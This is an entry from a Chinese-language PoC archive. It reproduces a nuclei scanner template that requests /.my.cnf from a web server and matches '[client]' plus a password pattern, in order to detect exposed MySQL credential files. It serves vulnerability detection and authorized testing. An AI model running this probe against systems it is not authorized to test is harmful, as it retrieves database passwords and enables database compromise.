---
title: 'mysql-config-exposure: MySQL Conifg - Exposure'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: MySQL Conifg
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/mysql-config-exposure.yaml
biupoc_url: https://poc.biu.life/ti/NZUjn4-3DbjWYI3TosuQlvtl79T79bM2RZr67kbnGQ2EkwNg9IF5qMBFJ2CezkVsO1_gS5BztmLLz015p2Kdhbk
references:
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/mysql-config-exposure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://docs.escape.tech/documentation/platform/vulnerabilities/exposed_mysql_config/
- https://www.rapid7.com/blog/post/2020/11/13/nicer-protocol-deep-dive-internet-exposure-of-mysql/
---

# mysql-config-exposure: MySQL Conifg - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NZUjn4-3DbjWYI3TosuQlvtl79T79bM2RZr67kbnGQ2EkwNg9IF5qMBFJ2CezkVsO1_gS5BztmLLz015p2Kdhbk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MySQL Conifg
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detects exposure of MySQL credentials, configuration, and command history via HTTP. Exposure of files such as .my.cnf and .mysql_history may lead to leakage of database passwords or SQL history, enabling attackers to compromise databases.

## PoC

```yaml
id: mysql-config-exposure

info:
  name: MySQL Conifg - Exposure
  author: theamanrawat
  severity: high
  description: |
    Detects exposure of MySQL credentials, configuration, and command history via HTTP. Exposure of files such as .my.cnf and .mysql_history may lead to leakage of database passwords or SQL history, enabling attackers to compromise databases.
  reference:
    - https://dev.mysql.com/doc/refman/8.0/en/option-files.html
  metadata:
    verified: true
    max-request: 1
  tags: exposure,config,mysql,database,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.my.cnf"

    matchers-condition: and
    matchers:
      - type: regex
        name: my-cnf-creds
        regex:
          - "password\\s*=\\s*[\"']?[^\"'\\s]+[\"']?"

      - type: word
        words:
          - "[client]"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201afd37fc0a5a2a4e9994f1bfe2a9cab3d3b34577e3ae28b3bc59bbaecff7c40a022100b214214ccca66d1dc6e4fffd8b1aef04ae9146bb445ebc2d8c9203b8379637dc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_mysql-config-exposure-mysql-conifg-exposure.yaml`](../../pocs/2026/2026_mysql-config-exposure-mysql-conifg-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/releases
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/mysql-config-exposure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://docs.escape.tech/documentation/platform/vulnerabilities/exposed_mysql_config/
- https://www.rapid7.com/blog/post/2020/11/13/nicer-protocol-deep-dive-internet-exposure-of-mysql/
